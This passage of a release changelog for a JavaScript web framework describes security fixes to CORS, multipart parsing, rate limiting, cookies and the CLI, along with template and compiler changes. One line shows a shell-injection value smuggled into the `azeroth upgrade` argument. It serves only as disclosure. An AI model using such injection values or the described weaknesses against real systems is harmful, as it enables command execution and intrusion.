- **`sse()` leaked its producer, heartbeat and request root when the client was already gone.**
  It registered an abort listener without checking `signal.aborted` first, and a listener added
  to an already-aborted signal never fires, so a disconnect during setup left the 15s heartbeat
  armed and the producer pending forever. Measured 13 heartbeats produced after the client left,
  with zero teardowns.

- **An SSE producer failure was reported to the client as SUCCESS.** The catch discarded the
  error and called `close()`, which emits the `[DONE]` terminator, so a ledger or price stream
  that died after page one was consumed as complete and the operator got no signal at all. The
  stream now ends WITHOUT the terminator and the error is reported through a new `onError`, or
  rethrown so the runtime sees it.

- **`maxFileSize` was bypassable, and binary uploads were silently corrupted, via `filename*=`.**
  Part classification matched only `filename=`, so the RFC 8187 form was treated as a text field:
  exempt from the per-file cap (a 300 KB part passed a 1 KB limit) and UTF-8 decoded rather than
  preserved (`89504e47fffe0001` came back as `efbfbd504e47efbfbdefbfbd0001`), which is exactly
  the mangling the module documents itself as avoiding. The inverse also worked: a `;` inside a
  quoted `name` forged a filename. Parameters are now scanned outside quoted strings only, and
  `filename*` is decoded and takes precedence.

- **A hostile multipart boundary made the parser quadratic.** The client picks both the boundary
  and the bytes, and the buffered parser searched with no skip heuristic and an un-prefixed
  delimiter, so 63 ms of blocked event loop per MiB (14x a benign boundary) ran BEFORE any
  part-count limit. The buffered path now uses the same CRLF-prefixed delimiter the streaming
  path always did: 1 MiB of dashes went from 41.5 ms hostile / 2.0 ms benign to 0.9 / 0.8.

- **Compression ignored `q=0`, so responses were encoded with codings the client had explicitly
  refused** (`br;q=0, gzip` was served br). Weights are now parsed, `q=0` is a refusal, and the
  heaviest weight wins. `Cache-Control: no-transform` is honoured, and a compressed response
  carries its own ETag so a cache can no longer serve gzip bytes as identity - with the
  conditional path accepting an encoding-suffixed validator only while the client still accepts
  that coding, so revalidation still answers 304.

- **`staticFiles` advertised `Last-Modified` and ignored `If-Modified-Since`**, so every
  conforming cache, CDN and `curl -z` got a full retransmission. It is now honoured, with
  `If-None-Match` keeping precedence.

### Security (http middleware)

- **A throwing CORS origin predicate or rate-limit store took the process down.** The idiomatic
  subdomain allowlist is `origin: (o) => new URL(o).hostname.endsWith('.example.com')`, and
  browsers themselves send the literal `Origin: null` for sandboxed iframes, so one curl was an
  unauthenticated kill. A predicate throw is now a denial, and a store outage or throwing key
  fails CLOSED to a 429 rather than a rejection.

- **`cors({ origin: true, credentials: true })` reflected any origin, including `null`, with
  credentials.** The guard against `*`-with-credentials existed but DOWNGRADED to reflecting the
  caller's Origin while still sending `Access-Control-Allow-Credentials: true`, which is strictly
  worse: browsers block the former and honour the latter. Any website could read an authenticated
  response. That combination now throws at wiring time, and the scaffolded backend template names
  an explicit dev origin instead.

- **`serializeCookie` interpolated `path` and `domain` raw**, despite documenting that it
  validates attribute values. Since duplicate cookie attributes are last-wins, a tenant-derived
  path could widen a session cookie across every sibling subdomain, and a CRLF in one killed the
  process through `writeHead`. Both are now validated against their RFC 6265 grammars, and a
  non-finite `maxAge` no longer emits `Max-Age=NaN`.

- **The rate limiter was decorative in every real deployment.** Its default key is the TCP peer,
  so behind any proxy every client shared ONE bucket and the configured limit became a global
  budget: 100 requests per minute locked out the whole service. `trustProxy` fixed only a
  single-proxy chain because `trustedHops` was never forwarded and was absent from the options.
  And the key used the full IPv6 /128, so one VPS with a routed /64 had 2^64 free buckets and
  never tripped the limiter at all, with nothing spoofed. `trustedHops` is now forwarded, keys
  bucket IPv6 to a configurable prefix (default /64) via the new `ipBucket`, and a runtime with
  no client identity refuses loudly instead of silently sharing one bucket.

- **The limiter's own memory was unbounded**: it swept on a fixed 60s interval regardless of
  `windowMs`, had no entry cap, and accepted an attacker-sized key. The sweep now tracks the
  window, the map has a capacity with oldest-key eviction, and keys are bounded.

- **CORS preflights bypassed the limiter entirely** in the middleware order the framework itself
  scaffolds, giving an unmetered request channel. Preflights now delegate through the inner
  handler and carry its `RateLimit-*` headers.

- **Preflight reflected `Access-Control-Request-Headers` verbatim**, approving Authorization and
  any CSRF header the caller named, which removed the last mitigation once an origin check was
  permissive. The default is now the CORS safelist plus Content-Type.

- **`securityHeaders()` silently overwrote a handler's stricter header**, so a route hardened with
  `X-Frame-Options: DENY` was downgraded to the global `SAMEORIGIN`. A baseline value now yields
  to a header the response already carries, while an explicitly configured value still wins.

- **HSTS was emitted over plaintext on the client's word**, contradicting the module's own stated
  guarantee, by reading `X-Forwarded-Proto` with no trust gate - the same header the adapter
  refuses to believe without `trustProxy`. It is now gated by an explicit option, and the
  pre-existing test that asserted the vulnerable behavior has been corrected.

- **`logRequests` emitted NO record when `Host` was malformed.** It built a URL to get the path,
  which throws on an authority the router never parses, and observer throws are swallowed by
  design - so a request was fully served with no audit line at all. It now uses the kernel's own
  string scan.

- **`prettySink` could be line-forged**: string fields and the message were interpolated raw
  while non-strings went through `JSON.stringify`, so a newline in a user-supplied field wrote a
  second line indistinguishable from a real record. Control characters are now escaped.

- **`loadConfig` printed a `secret: true` variable's raw value in the boot error**, straight to
  stderr and CI logs, because the redaction covered the object's serializations but not the
  failure path. It now names the variable without echoing the value, and `flag`/`oneOf` accept
  `secret` too.

- **`parseCookies` dropped any cookie named after an `Object.prototype` member** (`toString`,
  `constructor`) because membership was tested with `in` on a plain object, returning the
  inherited function. The record is null-prototype now.

### Security (contract layer)

- **A guard key that addressed no route was silent, leaving those routes unguarded.** `mountApi`
  enforced handler coverage at boot and had no equivalent check for guards, and the type could
  not catch it either: `Guards` is inferred from the map literal, so TypeScript's
  excess-property check only fires when NO key is valid, and every real map has a valid key
  (usually `'*'`). A renamed group, or a wildcard written for an absolute path and then mounted
  as a subtree, therefore produced an unauthenticated endpoint with no compile error, no boot
  error and no log line - and because a pure gate (auth, CSRF, rate limit) adds nothing to the
  context, no handler type changed either. An unmatched guard key now throws at mount, naming
  the key and listing the known routes. The doc comment that claimed the type caught this has
  been corrected to describe what the code actually guarantees.

- **Three prototype-shadowing lookups in the mount are own-property only.** A route keyed
  `toString` crashed the mount with an opaque spread error, and a query or multipart field named
  `constructor` was silently replaced by the inherited function and 422'd the route forever.

### Changed (schema)

- **Schema composition is object composition; no `extend`/`pick`/`omit` was added.** An input
  schema and the stored shape it grows into share fields, and the obvious fix was three new
  combinators. They are not needed: `object()` takes a plain literal, so keeping the FIELDS as
  the reusable value lets `{ ...entryFields, id: number() }` extend, destructuring omit, and
  selection pick - with exact inference and the constraints carried along, which a typecheck
  now pins. Three functions that re-express what the language already does would have been
  surface to learn, document, and keep working for nothing. The fullstack template shows the
  pattern instead of repeating `name` and `message` across its two schemas.

### Fixed (schema)

- **`phone()` accepted a malformed number built from the `00` international prefix.** With a
  default country, `00989170459330` was normalised by stripping a single leading zero and
  prepending the calling code, producing `+980989170459330` - fifteen digits beginning with
  the Iranian calling code, so it passed both the digit-count bound and the country filter.
  A silently accepted wrong number is worse than a rejected right one: `00` is now read as
  the international call prefix before national normalisation runs, so `00989170459330` and
  `+989170459330` are the same number, and `0014155551234` is correctly judged as `+1`.

### Added (compiler)

- **`azeroth/markup-indent` lints the indentation of markup tags.** ESLint's own `indent`
  cannot: the ESLint plugin lints the PROJECTION, whose whitespace the compiler re-flows, so
  a report there would name a column the author never wrote - which is why the whole layout
  rule family is off on `.azeroth`. This rule reads the original source instead, so its
  positions and its fix are the author's own text. It judges each element as a WHOLE - the
  opening tag, every attribute that starts a line, the `>` that closes a wrapped tag, and the
  closing tag - because moving the opening tag alone is how an indentation autofix leaves a
  file worse than it found it. Expression holes are skipped entirely (their contents are
  TypeScript) and so is text, and only lines a tag OPENS are judged, so `<b>a</b><i>b</i>` on
  one line stays an authoring choice. Configure it with the `markupIndent` plugin option
  (spaces per level, `0` disables, default `4`); the ESLint processor reports it as
  `azeroth/markup-indent` and `eslint --fix` applies it. Measured against every `.azeroth`
  file in the repo and a real production app before it was allowed near a fix: zero false
  positives, and it found one genuine defect.

### Fixed (compiler)

- **A `deferred` or a wrapper block inside a module-level composable compiled to invalid
  JavaScript.** Module-scope regions are pre-filtered for a keyword before the nested lowerer
  runs, so keyword-free code stays byte-identical and keeps a clean source map - but that
  filter hand-listed `state|derived|effect`, three of the ten words that can start a lowerable
  construct. A `deferred slow = heavy;` or a `cleanup { ... }` in a composable therefore fell
  through and was emitted VERBATIM, which is not valid JavaScript. The projection lowered the
  same code correctly, so the editor and `azeroth check` were green and the failure only
  appeared when the bundle ran. The filter is now derived from the keyword table
  (`LOWERABLE_WORDS`), so a keyword is covered by declaring it there. The factories and `form`
  stay out of it deliberately: the nested lowerer does not transform them, and listing them
  would cost the verbatim mapping of any module that uses `form` or `store` as a plain name.

### Changed (http)

- **Handlers are keyed by the contract's DOTTED ROUTE PATH; the nested handler tree is gone.**
  BREAKING. One route had two addressing schemes: guards were always dotted (`'admin.orders'`,
  `'admin.*'`), while handlers were a nested object that had to mirror the contract's shape. The
  nesting bought nothing at runtime - the mount already computed the dotted path one line above
  the handler lookup, to resolve guards - and it cost a feature its independence: to be spread
  into the mount it had to be wrapped at exactly the depth it lands, so a feature file knew which
  group it belonged to and moving a service under a new prefix edited every feature. Now
  `handlers: { 'guestbook.sign': ... }` shares the guards' key space, assembling features is a
  plain spread with no wrapper, and a key that is not a route path is a compile error rather than
  a silently ignored entry. To migrate, flatten each nesting level into a dotted key.

- **`@azerothjs/http/api/client` is now `@azerothjs/http/api/shared`.** BREAKING, and the old
  specifier is gone rather than aliased. A contract is ONE declaration both halves read, but a
  contract file had to import `defineContract` from a path named `client` - which reads as
  "contracts are a client-side thing", the exact opposite of what they are. The subpath never
  meant "the client's half"; it meant "the half that is safe to put in a browser bundle", and
  the name taught the wrong model to at least one reader. `shared` says what it is. The
  boundary itself is unchanged and still statically proven: the entry cannot reach `mountApi`,
  `guard`, or anything Node, so importing it can never drag the server into a bundle. To
  migrate, replace the specifier; nothing else moves. Note for whoever cuts the release: the
  fullstack template now imports the new specifier, so a scaffolded app only resolves once this
  version is on the registry - templates pin the version they ship beside, and until then a
  local scaffold must point its `@azerothjs/*` deps at the workspace.

### Added (http)

- **`group(prefix, routes)` writes a service's base path once.** In a real 17-route app, 14 routes
  restated `/admin` and 3 restated `/pay`, which is a rename waiting to go half-finished. `group`
  prepends the prefix to every route it wraps, including nested groups. Paths stay EXPLICIT
  strings rather than being derived from key names, because a key and its path legitimately differ
  - `signIn` answers `/session` - and a framework that guessed would be wrong exactly where it
  matters.

- **`merge(...groups)` refuses to lose a route.** Combining feature groups was an object spread,
  which is last-wins: two features that happened to pick the same key dropped one of the routes
  out of the API with nothing failing anywhere, and the router's own duplicate check only fires if
  the two also share a method and a path. `merge` throws on a duplicate key, naming it, at module
  load - so the failure is at boot in every environment rather than a 404 in production.

- **`only()` makes a group guard usable: guard the wildcard, name the exceptions.** Guarding an
  admin console meant listing every route by hand - twelve `'admin.x': [requireAdmin]` lines -
  purely so the one route that must NOT be guarded (signing in, which is how you get past the
  guard) could be left out. That is backwards: the default was unguarded, and a route added
  later was silently public. `'admin.*': [requireAdmin]` now covers the group, and
  `'admin.signIn': only([...])` declares a complete chain that replaces everything it would
  otherwise inherit. The opt-out is EXACT-PATH only, because a wildcard cancelling another
  wildcard would make a route's real chain depend on declaration order. Crucially it resets the
  TYPE as well as the runtime chain: an opted-out handler cannot read a field no guard attached,
  which would otherwise be an `undefined` behind a property TypeScript promised was there.

- **`implement()` lets a feature type its handlers from its own routes.** A feature owning part
  of a larger contract had to describe its handlers by reaching for the assembled tree and
  narrowing it - `Pick<HandlersWithGuards<typeof contract, Record<never, never>>['admin'],
  'signIn' | 'overview' | ...>` - which imports the whole contract to say something local,
  names every route a third time, and hardcodes the guard additions as "none". The observable
  cost was that handlers went back to hand-annotating their own context, which is exactly the
  work the derived types exist to do. `implement(routes, handlers)` is identity at runtime and
  types the handlers against that group alone, with the guards' additions as an optional second
  type argument, so a feature file needs no reference to the contract it joins and a missing,
  extra, or wrongly-typed handler is a compile error at the feature rather than at the mount.

### Fixed (http)

- **`route()` let a GET declare a request body.** The six verb helpers cover every
  `ApiMethod`, and `get`/`del` take a definition type with no `input` field - but `route`,
  the primitive they are built on, accepted `{ method: 'GET', input }` and produced a
  contract whose client would send a body no GET should carry. Its definition type is now
  conditional on the method, so a literal bodyless method narrows exactly as the helper does
  while a widened `ApiMethod` still type-checks - which is the one thing `route` is for, and
  why it stays: assembling a contract from configuration, where the method is not a literal.
  It is the same primitive-plus-sugar pairing `app.route` has with `app.get`.

### Changed (http)

- **The contract docs lead with the verb helpers.** `get`, `post`, `put`, `patch`, `del` and
  `query` have always shipped, but every example taught `route({ method: 'GET', path: '...' })`
  instead - the general form, three tokens longer, with the method buried in a property. The
  verb form is also strictly SAFER: `get`/`del` take a definition with no `input` field at all,
  so `get('/x', { input })` does not compile, while `route({ method: 'GET', input })` happily
  declares a body on a GET.

  Worth knowing when converting: `del` and `get` being bodyless is what surfaces a DELETE
  that carries a request body. The portable replacement is usually the QUERY STRING rather
  than a path param - `del('/things', { query })` keeps the schema at the boundary, while
  `/things/:id` moves the identifier into a raw `string` with no schema behind it (there is
  no `params` validator by design; a path param is matched, not parsed).

- **The contract's response model is one concept.** A route's response contract is the
  per-status `responses` map, and `output` is the declared shorthand for its 200 entry -
  the docs said as much, but the mount only half-believed it: `reply(200, ...)` validated
  against `responses[200]`, while a PLAIN 200 return only validated when `output` was
  declared, so a route carrying `responses: { 200: shape }` alone sent plain returns to
  the wire unchecked. Both paths now share one per-status lookup, and the OpenAPI exporter
  derives the 200 entry and the contract-violation 500 from that same rule, so the
  document matches what the mount enforces. Alongside it, the boundary's schema
  unification (native `safeParse` when present, `~standard.validate` otherwise) now lives
  in one module shared by the server mount and the client's pre-flight check, and
  `RouteSchema<T>` names what was always structurally true: any Standard Schema validator,
  with the native schema's extras discovered by capability, never required.

### Removed (http)

- **The browser entry no longer exports `guard`.** BREAKING for anyone who imported it from
  `@azerothjs/http/api/shared`, which nothing in either repo did. A guard runs on the server, in
  front of a handler; there is nothing for one to do in a browser, and the entry's own header
  states that the guard and mount half "lives only in the root entry". Exporting it there was
  server surface leaking into the one entry whose whole job is to be safe to bundle. `guard`,
  `Guard`, and `GuardContext` come from `@azerothjs/http/api` as they always did.

- **The contract layer's dead type machinery is gone.** An audit of all 46 exports in the layer,
  each verified by deleting it and re-running the type-level assertions under `tsc`: the
  `StandardSchemaV1` re-export (no consumer, and in neither entry, so no package consumer could
  even see it), `Guard`'s phantom `__add` field (`AddOf` infers through the call signature, so the
  declaration was its own only reference), the unused outer `infer` in `AddOf`, and the outer
  conditional in the client's `Call` type, which tested `extends Record<string, never> | unknown`
  - unconditionally true, making its `never` branch unreachable. Nothing observable changes; there
  is simply less to read. Deliberately KEPT despite having no consumer yet: `uncontracted`, which
  is how an existing app burns down onto contracts one route at a time, and the OpenAPI exporter
  plus explorer, 42% of the layer and the only path by which a non-TypeScript client can consume
  the API at all.

- **A route's response schema is resolved in one place.** The rule that `responses[status]` wins
  and `output` is the shorthand for the 200 entry was implemented twice, independently, in the
  mount and in the OpenAPI exporter - which is how a document starts describing something the
  server does not enforce. Both now call one `responseSchemaFor`. In the same pass the mount's
  "first value wins" flattening of repeated query parameters and repeated multipart fields, two
  copies of one loop with a comment on the second promising it matched the first, became one
  shared helper.

### Added (create-azeroth)

- **The devtools panel is wired into the templates that can host it.** A framework whose pitch
  is a visible reactive graph shipped starters that never showed it. `frontend` and the
  fullstack `application` now mount the inspector in dev, and the fullstack `server` attaches
  the bridge its Server tab reads, so "every request is a reactive root" is something you can
  watch rather than something the README asserts. `backend` deliberately gets none: the panel
  is a page and that template serves none, so it gets a README note on pointing another app's
  Server tab at it instead. Dev-only by construction, not by convention - the client calls sit
  behind `import.meta.env.DEV`, which a build replaces with `false` so the branch and its
  dynamic import are eliminated entirely, and `attachDevtools` throws under
  `NODE_ENV=production` and accepts only localhost origins. The call goes BEFORE
  `render`/`bootClient`, because the runtime only registers primitives constructed after the
  hook is installed; placed after, the panel opens on an empty graph.

- **The dev port is declared, not inherited.** The fullstack README promised "vite on :5173"
  twice while nothing in the project said so - it was vite's implicit default, so a busy 5173
  moved the app to 5174 and the README quietly became wrong (and now the devtools bridge URL is
  written against those ports too). Both client templates declare `server.port` explicitly, and
  because a tailwind overlay REPLACES `vite.config.ts` wholesale rather than merging into it,
  the overlay copies had to restate it - a new test scaffolds every option combination and
  asserts the port and the `/api` proxy survive. Servers stay on 3000: it is the Node
  convention and it is already baked into `.env.example`, `EXPOSE`, `docker run -p`, and the
  `config.port` default. Vite still steps to the next free port rather than failing, so a busy
  machine is still a working first run.

- **Every template ships an `.editorconfig`.** The same one the framework itself uses: UTF-8,
  4-space indent, final newline, trimmed trailing whitespace, and single quotes for
  TypeScript (including the JetBrains key that actually enforces it). A scaffolded app
  therefore formats the way its own source is written from the first keystroke, in any editor,
  with no extension to install. It ships under its real name rather than the `_`-prefixed form
  `.gitignore` needs, because npm reads a nested `.gitignore` as pack-ignore rules and has no
  such handling for this file - the pack test asserts all three arrive.

- **The template READMEs are a proper first page.** Each scaffolded app now opens with a
  centered header and badges, then walks the reader from `npm install` to deploy: a "start
  here" block that says what they will SEE, the scripts and structure as tables, a worked
  example of the thing that template teaches (writing a component, adding a route, the
  fullstack canon tour), and a "next" section that names the one-line change for adding a
  page, an endpoint, or a loader. The `--router` and `--tailwind` overlays append matching
  sections instead of a bare paragraph. Every backticked path in every README is checked to
  exist in the scaffolded tree.
- **CI ships with every shape**, not only `fullstack`. The `frontend` and `backend`
  templates both advertise `npm run check` as their gate and had no workflow to run it.
- **The templates use the `azeroth test` verb**, closing the last gap in the README's promise
  that "every template ships the `azeroth` verbs as its scripts".
- **The shipped tests are typechecked.** All four `tsconfig.json` files scoped `include` to
  `src`, so the `tests/app.spec.ts` every template ships was in no program: a broken test type
  passed `npm run check` and only failed at `npm test`.
- **A test asserts the dependency contract in both directions** - every package a template
  imports is declared in the manifest that owns it, and every declared dependency is used or
  named on an allowlist of bin/loader packages that carry their reason inline (`jiti` loads
  the ESLint TS config, `@azerothjs/language-server` ships `azeroth-tsc`), so a future depcheck
  cannot prune them.

### Changed (create-azeroth)

- **The backend template teaches middleware instead of three toy routes.** `app.use` and
  `app.with` appeared in NO template, so the one thing every real backend needs on its first
  day - a middleware that authenticates a request and attaches something to the context - was
  the one thing a reader never saw. `/hello/:name` and `/echo` are replaced by a single route
  on an `app.with` fork that covers everything they did (a typed path param, `readJson` with
  its body limit and Content-Type check, a `ValidationError` landing in the envelope's
  `error.fields`, a 201 with a shaped body) plus three things they did not: scoped middleware,
  typed context additions read with no cast (`context.userId`), and rejecting a request before
  the handler runs. `/healthz` stays: it is infrastructure every orchestrator probes, not a
  demo. The template's own test grew from three cases to five, and now covers the middleware
  veto and the field map.

- **The fullstack template's wiring files carry code, not lectures.** `server/src/contract.ts`
  was 27 comment lines around 20 lines of declaration - 57% prose, in the file a reader opens
  every time they add a route, explaining what the README already explains better. The
  template's wiring dropped from 485 lines to 403 with nothing removed but narration. What
  survives states a constraint the code cannot: this file is client-safe so importing a service
  here would bundle the server, the key path IS the client's call path, a trailing space
  survives SSE framing while a leading one is eaten, devtools must install before the first
  render. The declaration now reads as an example worth copying rather than a tutorial to skim.

- **The fullstack template teaches both kinds of route, and streams.** It implied everything
  belonged in the contract, which is wrong and is why the contract felt like overhead: the
  typed client REFUSES a multipart route by design, and a streaming response has no JSON body
  to validate, so uploads, webhooks, redirects and token streams were never its job. The
  server half now has `src/stream.ts` beside `src/contract.ts` holding the raw routes, with
  `GET /api/assistant` as a worked server-sent token stream, and the README states the rule:
  the contract is for routes whose whole request and whole response are JSON values worth
  validating, everything else owns its own `Response`. The home page consumes it with the
  `stream` keyword - which no template previously demonstrated - accumulating events into one
  reactive string, and its Stop button cancels the request, which is where a real handler
  stops paying a model provider.

- **Import depth is now a tested constraint.** The tailwind overlay ships its own copy of the
  guest-book page, so fixing the base template's deep import left the overlay's behind - a
  `--tailwind` app still got `../../../server/src/contract.ts`. Both are fixed, and a test now
  scaffolds every template and option combination and rejects any import climbing more than one
  directory, with `application/src/api.ts` whitelisted as the single cross-half seam. Path
  aliases are deliberately NOT the answer here: the zero-build server halves run under plain
  `node`, which does not read tsconfig `paths`, and the compiler's build-time gate for
  `.azeroth` files uses fixed options with no `paths` either - so an aliased import would
  resolve to nothing and silently type as `any` in the one place that is supposed to catch it.

- **The fullstack template's server boots from two files instead of three, and a page no
  longer climbs out of its own half.** `server/src/config.ts` held twenty lines read by exactly
  one importer, so the environment moved to the top of `server/src/main.ts` beside the logger,
  the pipeline, `serve` and shutdown - the same fold the backend template got, for the same
  reason, and `server/src/app.ts` stays a separate pure module so `app.handle(new Request(...))`
  remains a socket-free test. Separately, `application/src/pages/guest-book.azeroth` reached the
  shared schema through `../../../server/src/contract.ts`: three levels up, out of the page
  directory, out of `src`, and across into the other half, which broke the moment a page moved.
  `application/src/api.ts` is now the one seam that crosses halves - it already owned the
  contract-derived client, so it re-exports the shapes pages need and a page imports client and
  schema from one place. The cross-half relative import stays visible in that file, because
  compile-time coupling to the server's declaration is the point.

- **The backend template boots from one file instead of three.** `src/config.ts` held twenty
  lines read by exactly one importer, so the environment now lives at the top of
  `src/main.ts`, where the values are used: `.env` first, then the typed `loadConfig` block,
  then the logger, the edge pipeline, `serve`, and shutdown - the whole outside world in the
  order it happens. `src/app.ts` is untouched and stays a separate module on purpose. That
  boundary is not stylistic: because `buildApp` cannot see the config, it cannot accidentally
  read the environment, which is what keeps `app.handle(new Request(...))` a socket-free test
  with no fixtures. Merging all three into a single file would have needed an
  `import.meta.main` guard to keep the test from booting a real server, and that is Node
  24.2+ while the template's floor is `>=24` - on 24.0 the guard is `undefined` and the
  server silently never starts.

### Fixed (create-azeroth)

- **The fullstack template linted its own build output.** `dist-server/` - the SSR bundle
  from `vite build --ssr` - was missing from the ESLint ignore list, so running
  `azeroth check` after `azeroth build` reported thousands of style errors in generated
  code.
- **Four dependencies were used but never declared**, resolving only through npm's workspace
  hoisting and auto-peer-install. `fullstack/application` imports `@azerothjs/http` directly
  and pulls `@azerothjs/schema` into the BROWSER bundle through the shared contract while
  declaring neither; `backend` and `fullstack/server` never declared `azerothjs`, a required
  peer of both `@azerothjs/http` and `@azerothjs/kit`; and `fullstack/application` ran
  `azeroth` in three of its own scripts without declaring the CLI. Each worked until the half
  was extracted from its workspace or an upstream package dropped a dependency.
- **The fullstack `.dockerignore` was never read.** Docker reads it from the build-context
  ROOT, and the documented build is `docker build -f server/Dockerfile .` from the project
  root - so the file sitting beside the Dockerfile did nothing, and `COPY application
  ./application` shipped `application/node_modules` into the image. It now lives at the root
  with `**/`-prefixed patterns, because a bare `node_modules` matches only the top level and
  this is a workspace.
- **A fullstack scaffold offered to commit its request logs.** The server writes NDJSON to
  `logs/` from its first boot; the root `.gitignore` never mentioned it, and the server half
  shipped no `.gitignore` of its own. The `backend` template had this right all along.
- **`.gitignore` ignored a directory that does not exist.** Three templates listed
  `.azeroth-types/` while the compiler writes its declaration mirror to `.azeroth/types` - so
  the entry was dead AND the real mirror was left untracked-but-unignored. The ESLint configs
  had the correct path all along.
- **`engines` promised a Node that cannot run the code.** The `backend` and `fullstack`
  templates run TypeScript with no build step, and their Dockerfiles (`node:24-slim`), their
  CI, and their own source comments all say Node 24 - while `engines` said `>=22`, which
  cannot strip types unflagged before 22.18. They now say `>=24`; `frontend` stays at `>=22`
  because vite compiles it.
- **One house style, not two.** The four ESLint configs had drifted into pairs: `frontend`
  and `backend` kept the core `indent` rule and allowed TypeScript `private`, while both
  `fullstack` halves dropped `indent` and banned `private`/`protected` in favour of native
  `#private`. Which rules you got depended on which template you picked. They are unified, and
  `indent` is enforced everywhere - the `=> ({ ... })` autofix problem cited when it was
  removed does not reproduce on any template source.
- **`.azeroth`-only ESLint config in templates with no components.** Both server templates
  carried the `.azeroth` ignore and the `**/*.azeroth/*.ts` return-type override, copied from
  the frontend config. The `azeroth.configs.recommended` spread stays: its first entry has no
  `files` filter, so the reactivity rules genuinely reach server `.ts`.
- **The fullstack `preview` script served a broken app.** Carried over from the `frontend`
  template, where it is legitimate, it serves `application/dist` with no API - the exact
  first-click 404 the repo's own scaffold test guards against, and it was never in the
  fullstack README's script table.
- **Prose that described features the starter does not demonstrate.** The README, the SSR
  entry and the app shell all spoke of guards and loaders, but no route declares one, so the
  loader handoff is always `undefined`. The wiring stays (adding a loader is then a one-line
  change) and the comments now say so. An unused `EntryInput` export went with it.

### Fixed (docs)

- **Five reference pages documented packages that do not exist.** `packages/azerothjs/docs/` shipped
  `component.md`, `form.md`, `reactivity.md`, `renderer.md` and `server.md` as if each were its own
  package, complete with an npm badge and an `npm install @azerothjs/renderer` line, from before
  those packages were folded into the unscoped `azerothjs` entry. Published, every one of those
  badges would have rendered as "not found" and every install line would have failed. The pages are
  retargeted rather than deleted: they describe functionality that still ships, so the titles, the
  badges, the install blocks and the imports now all name `azerothjs`.

- **`App` had no documentation on hover.** The class the template's first line imports, its
  constructor, and `get`/`post`/`put`/`patch`/`delete` carried no doc comment at all, so an editor
  showed a signature and nothing else - while `use`, `with` and `register` beside them were
  documented in depth. The class now states what accumulates in `Ctx` and why registration order is
  load-bearing, with a worked example, and `get` records that it answers HEAD as well.

### Fixed (cli)

- **`azeroth upgrade` passed its target through a shell.** npm was spawned as one command
  STRING with `shell: true` (npm is `npm.cmd` on Windows), and the target came straight from
  the command line - so `azeroth upgrade "latest; <command>"` ran `<command>`. It is the one
  place the CLI broke its own rule that children are spawned as an argument array with no
  shell, which is exactly the hazard `azeroth doctor` flags in a project's own scripts. npm
  now takes an argument array with the platform's executable name chosen explicitly, and a
  target that could not be a version or a dist-tag is refused before any child runs.

- **`azeroth doctor`'s mirror-staleness check could never fire.** It looked for
  `.azeroth-types` while the compiler writes `.azeroth/types`, so every run reported "no
  mirror in use" - the check had never once executed against a real project.

### Added (release + contribution infrastructure)

- **GitHub Releases carry the changelog.** `scripts/release-notes.mjs` extracts the
  version's hand-written `CHANGELOG.md` section and the release workflow passes it as the
  release body alongside `--generate-notes`, so a release page reads: install block,
  curated changelog, then GitHub's own "What's Changed" PR list and compare link. A
  re-pushed tag now refreshes the notes instead of skipping them.
- **Commit messages are enforced.** A `commit-msg` hook runs `scripts/check-commit-msg.mjs`,
  a zero-dependency Conventional Commits check (strict about the type and summary, shape-only
  about the scope, transparent to git's own merge/revert/fixup messages).
- **A documentation issue form** (`.github/ISSUE_TEMPLATE/docs.yml`) for doc defects that
  are not code bugs.

### Fixed (release + contribution infrastructure)

- **The version bump no longer corrupts prose.** `bumpFiles()` replaced every `X.Y.Z` in a
  documentation file, which had rewritten a CONTRIBUTING sentence about reaching 1.0.0 into
  a false statement about a later version. Docs are now rewritten only at named anchors
  (`DOC_VERSION_ANCHORS`), CONTRIBUTING.md is no longer bumped at all, and the post-bump
  guard also catches bare `X.Y.Z` tokens instead of prerelease-shaped ones alone.
- **The release gate now matches CI before anything is published.** It runs lint, typecheck,
  build, publish contract, tests, leak, and publish smoke; previously typecheck, tests, and
  the leak check ran only in CI - after the tag push, which is after npm already had the
  version.
- **Issue and PR templates name packages that exist.** The dropdowns listed
  `@azerothjs/reactivity`, `renderer`, `component`, `router`, `store`, `form`, and `server` -
  none of which are packages - and omitted `http`, `kit`, `ws`, `cron`, `logger`, `schema`,
  `cli`, and `create-azeroth`. The feature-request example also proposed lazy route
  splitting, which already ships.
- **CHANGELOG compare links**: the missing `[1.0.0-beta.1]` definition is restored, so
  `[1.0.0-beta.2]` no longer skips a released tag.

## [1.1.0] - 2026-07-27

### Added (create-azeroth)

- **Template options.** The scaffolder grows a curated matrix, asked as yes/no prompts
  interactively and passed as flags in CI: `--router` (frontend) wires pages + nav on the
  framework's own client-side router - a route table, two pages, `<Link>` navigation, zero
  extra dependencies; `--tailwind` (frontend and fullstack) wires Tailwind v4 through
  `@tailwindcss/vite` with the starter's design tokens mapped to real utilities via
  `@theme inline`. The two compose. Options are overlays applied over one base per shape
  with three operations only - file copy, package.json merge, README append - no plugin
  API, no hooks.

### Changed (create-azeroth)

- **The starters look like a product.** Every template's landing view is redesigned around
  the signal strip - the component's real reactive graph as its hero (the `state` cell is
  the button; `derived` cells recompute from the same click) - over a token system with
  one ice-blue accent, paired light/dark backgrounds, and a monospace display voice. The
  fullstack home's health check and guest book gained honest loading / failed / empty
  states, a retry, and a submit-failure path.
- **Templates ship the framework's own lint canon.** Every shape carries an
  `eslint.config.ts` (loaded via `jiti`) with the house rules - allman blocks, 4-space
  indent, single quotes, the azeroth reactivity rules - and the server shapes now lint
  through `azeroth check` like the frontend ones.
- **Real favicons.** The placeholder `favicon.svg` is replaced by the brand PNGs
  (16/32 + apple-touch) in the frontend and fullstack templates.

## [1.0.0] - 2026-07-27

The first stable release. Every package, the `azerothjs` entry package, and both
editor integrations move to 1.0.0 in lockstep.

### Fixed (pre-1.0 release review)

An adversarial review against the built/packed distribution found and this release fixes:

- **A prop-less `<C/>` no longer crashes** a component that reads its props. The prop-less-tag
  optimization emits `C()`; the component now takes `props = {}`, so a defaulted/optional-props
  component used with no attributes renders instead of throwing `Cannot read properties of undefined`.
- **A builtin's `fallback` prop is no longer double-wrapped.** The compiler wrapped
  `fallback={(error, reset) => ...}` in an extra `() => (...)` thunk, so `<ErrorBoundary>` received
  `undefined` for its error/reset and `<Routes fallback>` crashed (blank app on any unmatched URL).
  A function-literal fallback now passes through; a bare-markup fallback is still wrapped.
- **Block-bodied render callbacks stay reactive.** A hole in markup returned from
  `{(row) => { ...; return <span>{ signal }</span>; }}` was emitted as a one-shot value and never
  updated; it is now wrapped in a getter like the expression-bodied form.
- **Component props parameters lower correctly.** A parameter named anything other than `props`
  (`component C(p: P)`) and NESTED destructuring (`{ pos: { x, y } }`) now work; a **rest element**
